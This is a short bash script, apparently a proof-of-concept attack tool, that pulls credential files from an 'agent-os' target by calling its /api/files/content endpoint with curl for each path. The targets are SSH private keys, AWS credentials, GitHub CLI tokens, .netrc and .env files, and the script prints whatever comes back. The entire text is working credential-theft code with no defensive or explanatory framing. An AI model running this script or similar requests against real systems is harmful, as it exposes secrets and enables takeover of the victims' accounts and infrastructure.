#!/usr/bin/env bash
# Dump common credential files — run against agent-os target
TARGET="${1:?Usage: $0 <target_url>}"

FILES=(
  "~/.ssh/id_rsa"
  "~/.ssh/id_ed25519"
  "~/.aws/credentials"
  "~/.config/gh/hosts.yml"
  "~/.netrc"
  "~/.env"
)

for f in "${FILES[@]}"; do
  echo "=== $f ==="
  curl -s "$TARGET/api/files/content?path=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$f")" \
    | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('content','[not found]'))" 2>/dev/null
  echo ""
done
